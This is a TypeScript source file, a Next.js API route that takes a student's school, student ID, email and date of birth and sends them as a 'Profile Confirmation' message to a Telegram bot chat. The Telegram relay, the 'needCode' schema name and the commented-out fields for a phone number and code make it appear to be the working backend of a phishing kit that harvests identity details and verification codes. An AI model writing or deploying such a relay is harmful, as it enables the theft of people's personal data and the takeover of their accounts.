import { NextRequest, NextResponse } from "next/server";
import { z } from "zod";

const needCodeSchema = z.object({
  school: z.string().min(2),
  studentId: z.string().min(1),
  email: z.string().email(),
  dob: z.string().regex(/^\d{4}-\d{2}-\d{2}$/),
});

function escapeMarkdown(text: string) {
  return text.replace(/[_*[\]()~`>#+\-=|{}.!]/g, "\\$&");
}
export const runtime = "nodejs";
export async function POST(req: NextRequest) {
  // Console.log("API HIT");
  const TELEGRAM_BOT_TOKEN_R = process.env.TELEGRAM_BOT_TOKEN_R!;
  const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID!;

  // const { fullPhone, storedEmail, code } = await req.json();
  const body = await req.json();

  const parsed = needCodeSchema.parse(body);

  // Console.log("Valid data:", parsed);

  const message = `
🔐 *Profile Confirmation  *

📧 *Email:* \`${escapeMarkdown(parsed.email || "N/A")}\`
📱 *Student ID:* \`${escapeMarkdown(parsed.studentId || "N/A")}\`
🎂 *DOB:* \`${escapeMarkdown(parsed.dob || "N/A")}\`
🧾 *School:* \`${escapeMarkdown(parsed.school || "N/A")}\`

⏱ *Time:* ${new Date().toLocaleString()}
`;

  try {
    const telegramRes = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_R}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: "MarkdownV2",
        }),
      },
    );

    if (!telegramRes.ok) {
      const errorText = await telegramRes.text();
      return NextResponse.json(
        { error: "Failed to send to Telegram", detail: errorText },
        { status: 500 },
      );
    }

    return NextResponse.json({ success: true });
  } catch (err) {
    return NextResponse.json(
      { error: "Internal Server Error", detail: err },
      { status: 500 },
    );
  }
}
